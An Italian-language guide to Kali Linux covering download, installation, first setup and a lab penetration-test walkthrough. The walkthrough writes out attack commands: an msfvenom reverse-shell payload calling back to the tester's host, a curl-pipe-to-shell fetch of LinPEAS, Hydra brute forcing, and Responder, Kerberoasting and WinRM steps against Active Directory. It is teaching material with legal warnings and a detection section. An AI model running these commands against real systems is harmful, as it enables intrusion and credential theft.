---
title: "Kali Linux: cos'è, download, installazione e come si usa"
slug: kali-linux
description: "Kali Linux: quale versione scaricare, come installarla su PC, VirtualBox e USB e i comandi per un penetration test, dalla scansione ad Active Directory."
image: /kali-linux-distribuzione-pentest-ethical-hacking.webp
draft: false
date: 2026-10-11T23:35:47.973Z
lastmod: 2027-01-01T00:00:00.000Z
categories:
  - guides-resources
subcategories:
  - concetti
tags:
  - Kali Linux
  - Penetration Testing
  - Ethical Hacking
  - Offensive Security
  - Security Tools
---
Kali Linux è una distribuzione Linux gratuita, basata su Debian e sviluppata da Offensive Security per penetration test, analisi forense e studio della sicurezza. Il modo più semplice per iniziare è la macchina virtuale già pronta: la scarichi, la apri in VirtualBox o VMware ed entri con `kali` / `kali`. Bastano 2 GB di RAM per il desktop, meglio 8 se usi Burp Suite. I comandi qui sotto valgono per Kali 2026.4, l'ultima versione al 31 dicembre 2026.

## Kali Linux: cos'è e a cosa serve

Kali raccoglie in un solo sistema centinaia di strumenti di sicurezza già configurati. È nata nel 2013 dopo BackTrack e la mantiene la stessa organizzazione delle certificazioni OSCP, OSEP e OSWE. Si usa per:

- [penetration test](/articoli/penetration-test/) di reti, applicazioni web e sistemi, con l'autorizzazione del proprietario;
- [vulnerability assessment](/articoli/vulnerability-assessment/), cioè trovare e classificare le debolezze;
- **analisi forense e reverse engineering** di dischi, memoria e programmi;
- **CTF e studio** su piattaforme come HackTheBox e TryHackMe.

Non è pensata come sistema di tutti i giorni, e gli sviluppatori la sconsigliano a chi non conosce Linux. Puoi partire lo stesso se la usi in macchina virtuale e impari prima i [comandi Linux essenziali](/articoli/top-100-comandi-linux/).

Tre cose da sapere subito:

- **È legale** installarla e usarla. È reato attaccare sistemi altrui senza permesso (art. 615-ter del codice penale).
- **Non ti rende anonimo**: non nasconde l'indirizzo IP.
- **Non ti rende un hacker**: scegliere lo strumento e capire il risultato resta compito tuo.

> Usa questi strumenti solo su sistemi tuoi, in laboratorio o con un'autorizzazione scritta.

## Kali Linux download: quale versione scaricare

Scarica Kali solo dal [sito ufficiale](https://www.kali.org/get-kali/). Se sei all'inizio scegli **Virtual Machines**; per installarla su un disco prendi la ISO **Installer**.

| Dove vuoi usarla | Che cosa scaricare | Che cosa sapere prima |
| --- | --- | --- |
| VirtualBox, VMware, Hyper-V | Virtual Machines | La scelta giusta per iniziare |
| Disco del PC | ISO Installer a 64 bit | Servono 20 GB; l'installazione guidata cancella il disco |
| Chiavetta USB | ISO Live Boot | Al riavvio perdi le modifiche, se non prepari la persistenza |
| Windows, senza VirtualBox | Kali per WSL | Niente attacchi Wi-Fi |
| Mac con chip Apple | ISO Installer ARM64 | Va in una macchina virtuale, per esempio con UTM |
| Raspberry Pi | Immagine ARM del tuo modello | Va scritta su una microSD da almeno 16 GB |
| Telefono Android | Kali NetHunter | Le funzioni dipendono dal root |

Prima di usarla controlla che la ISO sia integra. Su Linux e macOS:

```bash
shasum -a 256 kali-linux-2026.4-installer-amd64.iso
```

Su Windows:

```cmd
certutil -hashfile kali-linux-2026.4-installer-amd64.iso sha256
```

Il risultato deve essere identico all'impronta indicata sul sito. Se cambia anche un solo carattere, scarica di nuovo il file. Per sapere che anche l'elenco delle impronte viene davvero da Kali, controllane la firma: con la chiave ufficiale già importata, `gpg --verify SHA256SUMS.gpg SHA256SUMS` deve rispondere «Good signature».

## Come installare Kali Linux

### VirtualBox e VMware: la macchina già pronta

1. Estrai l'archivio scaricato con 7-Zip.
2. In VirtualBox premi **Aggiungi** e scegli il file `.vbox`. In VMware premi **Open a Virtual Machine** e scegli il file `.vmx`.
3. Assegna almeno 2 GB di RAM.
4. Avvia ed entra con utente `kali` e password `kali`.
5. Crea uno snapshot: se rompi qualcosa, torni indietro in un minuto.

Se la macchina non parte, attiva la virtualizzazione (Intel VT-x o AMD-V) nel BIOS; se lo schermo dà problemi, spegni l'accelerazione 3D.

Per i test Wi-Fi in macchina virtuale serve un adattatore USB che supporti monitor mode e iniezione di pacchetti.

### Kali Linux live: la versione portable su USB

Serve una chiavetta da almeno 8 GB, che verrà cancellata. Apri Etcher, scegli la ISO Live con **Flash from file**, indica la chiavetta con **Select target** e premi **Flash!**. Poi riavvia e scegli la chiavetta dal menu di avvio. Se il computer la rifiuta, spegni Secure Boot nelle impostazioni del firmware.

Per conservare file e impostazioni serve una partizione di persistenza, da creare a parte; poi all'avvio scegli **Live USB Persistence**.

### Kali Linux su Windows con WSL

Apri PowerShell come amministratore:

```powershell
wsl --install --distribution kali-linux
```

Riavvia il computer: al primo avvio Kali ti fa creare utente e password. Il sistema è minimo, quindi gli strumenti si aggiungono dopo, con i metapacchetti. Parti dal terminale; se vuoi anche il desktop, su WSL 2 c'è Win-KeX:

```bash
sudo apt update
sudo apt install -y kali-win-kex
kex --win -s
```

### Kali Linux in Docker

Se hai già Docker, un comando ti apre un terminale di Kali in pochi secondi:

```bash
docker run --tty --interactive kalilinux/kali-rolling
```

L'immagine è quasi vuota: dentro il container installa gli strumenti che ti servono, per esempio `apt update && apt -y install kali-linux-headless`. Va bene per un test veloce da terminale. Per il desktop, il Wi-Fi o un laboratorio completo resta meglio la macchina virtuale.

### Installazione su disco e dual boot con Windows

Salva prima i tuoi file altrove: un errore sulle partizioni può cancellare tutto. Per tenere anche Windows, spegni l'avvio rapido, libera almeno 20 GB e nell'Installer scegli l'opzione guidata che usa lo spazio contiguo più grande. Secure Boot va spento, perché il kernel di Kali non è firmato. Quando compare la domanda su GRUB, indica tu il disco: senza questo passaggio Kali non parte.

### Kali Linux in italiano

Non esiste una ISO italiana: con l'Installer scegli la lingua nella prima schermata. Nella macchina già pronta la tastiera è americana, e si cambia così:

```bash
sudo dpkg-reconfigure keyboard-configuration
sudo dpkg-reconfigure locales
```

Nel secondo menu seleziona `it_IT.UTF-8`, poi riavvia.

### Mac e MacBook Pro

Con un chip Apple crea una macchina virtuale in UTM, scegli **Virtualize** e usa la ISO Installer ARM64. Con un processore Intel serve invece l'immagine a 64 bit per PC.

### Kali Linux su Android e smartphone: NetHunter

| Edizione | Che cosa serve | Che cosa ottieni |
| --- | --- | --- |
| Rootless | Nessun root | Terminale, pacchetti di Kali e desktop |
| Lite | Telefono con root | In più, app NetHunter e Metasploit con database |
| Completa | Root e kernel per il tuo modello | In più, iniezione Wi-Fi e attacchi HID, in cui il telefono si finge una tastiera |

Parti dalla Rootless, che funziona senza root e non fa perdere la garanzia: i passaggi sono nella [documentazione di NetHunter](https://www.kali.org/docs/nethunter/). Il root invece riduce le protezioni e può farla decadere.

## Come usare Kali Linux: i primi passi

### Password predefinita e aggiornamento

La password `kali` è pubblica: cambiala subito, poi aggiorna il sistema.

```bash
passwd
sudo apt update && sudo apt -y full-upgrade
```

Ripeti l'aggiornamento con regolarità, ma non durante un test in corso. Per sapere quale versione hai:

```bash
grep VERSION /etc/os-release
```

La 2026.4 è uscita il 24 dicembre 2026 con il kernel 7.2 e cinque strumenti nuovi. Se hai già Kali non serve una nuova ISO: basta il comando di aggiornamento.

### Installare gli strumenti che mancano

Un metapacchetto installa un gruppo intero di strumenti. Su WSL comincia da quello predefinito:

```bash
sudo apt install -y kali-linux-default
```

Per una sola categoria usa `kali-tools-web`, `kali-tools-passwords`, `kali-tools-wireless` o `kali-tools-forensics`. Evita `kali-linux-everything`: occupa molto spazio e rallenta ogni aggiornamento.

## Tool di Kali Linux: quale usare in ogni fase

Parti dalla domanda, non dallo strumento. L'ordine segue le fasi di un attacco della Cyber Kill Chain.

- **Che cosa è esposto?** [Nmap](/articoli/nmap/) trova host e porte; [Shodan](/articoli/shodan/) mostra ciò che è già visibile su Internet.
- **Ci sono vulnerabilità note?** OpenVAS e [Nessus](/articoli/nessus/) le cercano con scansioni automatiche; i risultati vanno poi verificati. Nessus non è nei repository di Kali: si scarica dal sito di Tenable.
- **L'applicazione web è sicura?** [Burp Suite](/articoli/burp-suite/) serve a esaminare e modificare le richieste, [SQLmap](/articoli/sqlmap/) a verificare le SQL injection.
- **Le password reggono?** [Hashcat](/articoli/hashcat/) e John the Ripper lavorano sugli hash, [Hydra](/articoli/hydra/) prova gli accessi ai servizi di rete.
- **La vulnerabilità è sfruttabile?** [Metasploit Framework](/articoli/metasploit/) raccoglie exploit e payload.
- **Che cosa passa sulla rete?** [Wireshark](/articoli/wireshark/) analizza il traffico; [Bettercap](/articoli/bettercap/) ed [Ettercap](/articoli/ettercap/) simulano un attacco man-in-the-middle in laboratorio.
- **Fin dove si arriva dopo l'accesso?** [Impacket](/articoli/impacket/) lavora sui protocolli di Windows; [NetExec, l'erede di CrackMapExec](/articoli/crackmapexec/), prova credenziali e permessi su molti host insieme; [Ligolo-ng](/articoli/ligolo-ng/) e [ProxyChains](/articoli/proxychains/) raggiungono le reti interne.
- **Che cosa è successo su una macchina?** Autopsy esamina i dischi, [Volatility 3](/articoli/volatility-3-guida-memory-forensics/) la memoria.
- **Che cosa fa un binario?** Ghidra e GDB servono al reverse engineering.

## Comandi Kali Linux: un penetration test passo per passo

Qui trovi la catena completa, dal primo contatto fino alla rete interna. `192.0.2.10` è il bersaglio e `192.0.2.50` è la tua Kali: metti i tuoi indirizzi. Le macchine di laboratorio giuste sono quelle volutamente vulnerabili, su una rete **Host-only** di VirtualBox, che nessuno raggiunge da fuori.

![Dalla scansione al dominio](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDQ5MSIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7c2VxdWVuY2UmcXVvdDssIFsmcXVvdDtLYWxpIHwgTWFjY2hpbmEgYmVyc2FnbGlvIHwgQ29udHJvbGxlciBkaSBkb21pbmlvJnF1b3Q7LCAmcXVvdDsxICZndDsgMiB8IFNjYW5zaW9uZSBkaSBwb3J0ZSBlIHNlcnZpemkmcXVvdDssICZxdW90OzEgJmd0OyAyIHwgRXhwbG9pdCBvIHBhc3N3b3JkIHRyb3ZhdGEmcXVvdDssICZxdW90OzIgJmd0OyAxIHwgUmV2ZXJzZSBzaGVsbCZxdW90OywgJnF1b3Q7MSAmZ3Q7IDMgfCBSaWNoaWVzdGEgZGVpIHRpY2tldCZxdW90OywgJnF1b3Q7MyAmZ3Q7IDEgfCBIYXNoIGRhIHByb3ZhcmUgY29uIEhhc2hjYXQmcXVvdDtdXSI+CiAgPGRlZnM+CiAgICA8bWFya2VyIGlkPSJhcnJvdyIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmZmZmZiIvPgogICAgPC9tYXJrZXI+CiAgICA8bWFya2VyIGlkPSJhcnJvd1JlZCIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmMDEwMyIvPgogICAgPC9tYXJrZXI+CiAgPC9kZWZzPgogIDxyZWN0IHdpZHRoPSI1NjAiIGhlaWdodD0iNDkxIiBmaWxsPSIjNmIwMDAxIi8+CiAgPGxpbmUgeDE9IjEwMS4zMzMiIHkxPSIxMDAiIHgyPSIxMDEuMzMzIiB5Mj0iNDc5IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMSIgc3Ryb2tlLWRhc2hhcnJheT0iNiw0Ii8+CiAgPGxpbmUgeDE9IjI4MCIgeTE9IjEwMCIgeDI9IjI4MCIgeTI9IjQ3OSIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjEiIHN0cm9rZS1kYXNoYXJyYXk9IjYsNCIvPgogIDxsaW5lIHgxPSI0NTguNjY3IiB5MT0iMTAwIiB4Mj0iNDU4LjY2NyIgeTI9IjQ3OSIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjEiIHN0cm9rZS1kYXNoYXJyYXk9IjYsNCIvPgogIDxyZWN0IHg9IjM3LjQ5MDkiIHk9IjExNCIgd2lkdGg9IjMwNi4zNTIiIGhlaWdodD0iMzUiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMTkwLjY2NyIgeT0iMTM2IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj4xLiBTY2Fuc2lvbmUgZGkgcG9ydGUgZSBzZXJ2aXppPC90ZXh0PgogIDxsaW5lIHgxPSIxMDEuMzMzIiB5MT0iMTYzIiB4Mj0iMjc2IiB5Mj0iMTYzIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSI0Mi44ODM3IiB5PSIxODciIHdpZHRoPSIyOTUuNTY2IiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjE5MC42NjciIHk9IjIwOSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+Mi4gRXhwbG9pdCBvIHBhc3N3b3JkIHRyb3ZhdGE8L3RleHQ+CiAgPGxpbmUgeDE9IjEwMS4zMzMiIHkxPSIyMzYiIHgyPSIyNzYiIHkyPSIyMzYiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjEwMy4zNiIgeT0iMjYwIiB3aWR0aD0iMTc0LjYxMyIgaGVpZ2h0PSIzNSIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIxOTAuNjY3IiB5PSIyODIiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjMuIFJldmVyc2Ugc2hlbGw8L3RleHQ+CiAgPGxpbmUgeDE9IjI4MCIgeTE9IjMwOSIgeDI9IjEwNS4zMzMiIHkyPSIzMDkiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjE2OS45NjciIHk9IjMzMyIgd2lkdGg9IjIyMC4wNjciIGhlaWdodD0iMzUiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMjgwIiB5PSIzNTUiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjQuIFJpY2hpZXN0YSBkZWkgdGlja2V0PC90ZXh0PgogIDxsaW5lIHgxPSIxMDEuMzMzIiB5MT0iMzgyIiB4Mj0iNDU0LjY2NyIgeTI9IjM4MiIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iMTIwLjY2MSIgeT0iNDA2IiB3aWR0aD0iMzE4LjY3OCIgaGVpZ2h0PSIzNSIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIyODAiIHk9IjQyOCIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+NS4gSGFzaCBkYSBwcm92YXJlIGNvbiBIYXNoY2F0PC90ZXh0PgogIDxsaW5lIHgxPSI0NTguNjY3IiB5MT0iNDU1IiB4Mj0iMTA1LjMzMyIgeTI9IjQ1NSIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iMjAiIHk9IjI0IiB3aWR0aD0iMTYyLjY2NyIgaGVpZ2h0PSI3NiIgcng9IjgiIGZpbGw9IiMwMDAwMDAiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIyIi8+CiAgPHRleHQgeD0iMTAxLjMzMyIgeT0iNjkiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjAiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZmZmZmYiPkthbGk8L3RleHQ+CiAgPHJlY3QgeD0iMTk4LjY2NyIgeT0iMjQiIHdpZHRoPSIxNjIuNjY3IiBoZWlnaHQ9Ijc2IiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSIyODAiIHk9IjU2LjUiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjAiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZmZmZmYiPk1hY2NoaW5hPC90ZXh0PgogIDx0ZXh0IHg9IjI4MCIgeT0iODEuNSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyMCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmZmZmZiI+YmVyc2FnbGlvPC90ZXh0PgogIDxyZWN0IHg9IjM3Ny4zMzMiIHk9IjI0IiB3aWR0aD0iMTYyLjY2NyIgaGVpZ2h0PSI3NiIgcng9IjgiIGZpbGw9IiMwMDAwMDAiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIyIi8+CiAgPHRleHQgeD0iNDU4LjY2NyIgeT0iNTYuNSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyMCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmZmZmZiI+Q29udHJvbGxlciBkaTwvdGV4dD4KICA8dGV4dCB4PSI0NTguNjY3IiB5PSI4MS41IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjIwIiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmZmZmZmIj5kb21pbmlvPC90ZXh0Pgo8L3N2Zz4K)

### Scansione: trovare macchine, porte e servizi

```bash
# Macchine accese nella rete
sudo nmap -sn 192.0.2.0/24
# Tutte le porte TCP, poi i dettagli solo di quelle aperte
sudo nmap -p- -oA ports 192.0.2.10
sudo nmap -sC -sV -p 21,80,445 -oA services 192.0.2.10
# Exploit pubblici per la versione trovata
searchsploit "vsftpd 2.3.4"
```

`-sV` riconosce programma e versione, `-sC` lancia gli script di base, `-oA` salva tutto su file. Un risultato di searchsploit è un'ipotesi: la distribuzione può aver già corretto la falla senza cambiare il numero di versione. Le altre opzioni sono nella guida a [Nmap](/articoli/nmap/).

### Attacco a un sito web

Cerca prima le pagine nascoste, poi prova i parametri. Le liste di parole sono in `/usr/share/seclists`, dopo `sudo apt install seclists`.

```bash
# Pagine e cartelle nascoste
ffuf -u http://192.0.2.10/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt -e .php,.bak -fc 404
# File pericolosi e configurazioni deboli
nikto -host http://192.0.2.10
# SQL injection: elenco dei database, da una richiesta salvata con Burp Suite
sqlmap -r request.txt --batch --dbs
```

Un `.bak` è spesso la copia di un file PHP con dentro la password del database. Le prove a mano si fanno con [Burp Suite](/articoli/burp-suite/); il resto è nella guida a [SQLmap](/articoli/sqlmap/).

### Attacco alle password

```bash
# La lista rockyou va estratta una volta sola
sudo gunzip /usr/share/wordlists/rockyou.txt.gz
# Tentativi di accesso su SSH, quattro alla volta, stop alla prima password giusta
hydra -l admin -P /usr/share/wordlists/rockyou.txt -t 4 -f ssh://192.0.2.10
# Hash già presi: la ricerca avviene sul tuo computer
john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
john --show hashes.txt
```

[Hydra](/articoli/hydra/) fa rumore e può bloccare gli account: controlla prima il limite di tentativi. John e [Hashcat](/articoli/hashcat/) invece lavorano sul tuo computer e il bersaglio non se ne accorge.

### Exploit e reverse shell

Una **reverse shell** è un terminale del bersaglio che si collega a te. Prepari il file, ti metti in ascolto e lo fai eseguire sulla macchina di laboratorio.

```bash
# File per Linux che si collega alla tua Kali sulla porta 4444
msfvenom -p linux/x64/shell_reverse_tcp LHOST=192.0.2.50 LPORT=4444 -f elf -o shell.elf
# Ascolto sulla tua Kali
nc -lvnp 4444
# Cartella corrente disponibile via web, per scaricare il file dal bersaglio
python3 -m http.server 8000
```

Se la versione trovata ha un modulo pronto, [Metasploit](/articoli/metasploit/) fa tutto da solo: `msfconsole -q`, poi `search`, `use`, `set RHOSTS` e `run`.

### Privilege escalation: da utente a root

Appena dentro sei quasi sempre un utente normale. Questi comandi, lanciati sul bersaglio, cercano la strada per diventare root:

```bash
# Chi sei e che cosa puoi lanciare come root
id
sudo -l
# Programmi che girano con i permessi del proprietario
find / -perm -4000 -type f 2>/dev/null
# Controllo automatico: LinPEAS, scaricato dalla tua Kali
curl http://192.0.2.50:8000/linpeas.sh | sh
```

LinPEAS arriva con `sudo apt install peass` e sta in `/usr/share/peass/linpeas`: avvia il server web da quella cartella. In rosso e giallo segna le strade più probabili.

### Windows e Active Directory

```bash
# Cattura degli hash NetNTLMv2 in rete
sudo responder -I eth0 -v
# Cartelle condivise leggibili con un utente trovato
nxc smb 192.0.2.0/24 -u user -p 'Password1' --shares
# Kerberoasting: ticket dei servizi, da provare poi con Hashcat
impacket-GetUserSPNs lab.local/user:'Password1' -dc-ip 192.0.2.20 -request
# Mappa dei percorsi verso Domain Admin
bloodhound-python -d lab.local -u user -p 'Password1' -ns 192.0.2.20 -c All --zip
# Terminale remoto, se l'utente può usare WinRM
evil-winrm -i 192.0.2.10 -u user -p 'Password1'
```

L'ordine è quello di un attacco vero: prima un utente qualsiasi, poi i servizi con password deboli, infine il percorso verso l'amministratore del dominio. Ogni passaggio ha la sua guida: [Responder](/articoli/responder/), [Impacket](/articoli/impacket/) e [NetExec, l'erede di CrackMapExec](/articoli/crackmapexec/).

Se dalla macchina presa si vede un'altra rete, [Ligolo-ng](/articoli/ligolo-ng/) o [ProxyChains](/articoli/proxychains/) ti ci portano dentro. Alla fine annota comando, orario e risultato: senza, il report non si scrive.

## Come rilevare gli attacchi fatti con Kali e difendersi

Non si blocca Kali: si riconosce ciò che fanno i suoi strumenti, che girano anche altrove.

| Attacco | Che cosa vedi nei log | Prima difesa |
| --- | --- | --- |
| Scansione | Una sola origine tocca molte porte o molti host | Ridurre i servizi esposti e aggiornare gli altri |
| Brute force | Molti accessi falliti, poi uno riuscito | Autenticazione a più fattori e limite ai tentativi |
| Attacco al web | Raffiche di parametri anomali ed errori | Correggere l'applicazione e filtrare le richieste |
| Man-in-the-middle | L'indirizzo MAC del gateway cambia | Dynamic ARP Inspection sugli switch |
| Cattura di hash NTLM | Risposte LLMNR e NBT-NS inattese | Disattivare i due protocolli, sfruttati da [Responder](/articoli/responder/) |

Raccogli i log in un punto centrale e prova gli avvisi con una scansione autorizzata: se non scatta nulla, la regola va corretta. Per esercitarti dal lato della difesa c'è **Kali Purple**, una ISO separata con strumenti come Suricata, Zeek ed Elastic Security.

Proteggi anche la tua Kali, che contiene credenziali e report. Questo comando mostra le porte in ascolto e il programma che le apre:

```bash
sudo ss -tulpn
```

## Domande frequenti su Kali Linux

### Posso usare Kali Linux come sistema principale?

Puoi, ma non conviene: è fatta per i test, non per l'uso quotidiano. Tieni il tuo sistema e apri Kali in macchina virtuale.

### È meglio Kali Linux, Parrot OS o Ubuntu?

Kali se prepari le certificazioni Offensive Security o fai penetration test. Parrot OS ha strumenti simili e si presta di più all'uso generale. Ubuntu va bene per imparare Linux.

### Bastano 4 GB di RAM nel computer?

Per la Live da USB sì. Per una macchina virtuale sono pochi, perché li divide con il sistema che la ospita.

### Gli hacker usano davvero Kali?

È molto usata nei penetration test e nella formazione, ma non è obbligatoria: gli stessi strumenti girano su altre distribuzioni.

### Devo saper programmare?

Per iniziare no: servono prima terminale e reti. Bash e Python diventano utili per automatizzare un controllo o capire un exploit.

## Fonti

- [Kali Linux: immagini ufficiali, installazione e requisiti](https://www.kali.org/get-kali/)
- [Kali Linux: note di rilascio, a chi serve, utenti e metapacchetti](https://www.kali.org/docs/introduction/should-i-use-kali-linux/)
- [Kali NetHunter: edizioni per Android](https://www.kali.org/docs/nethunter/)
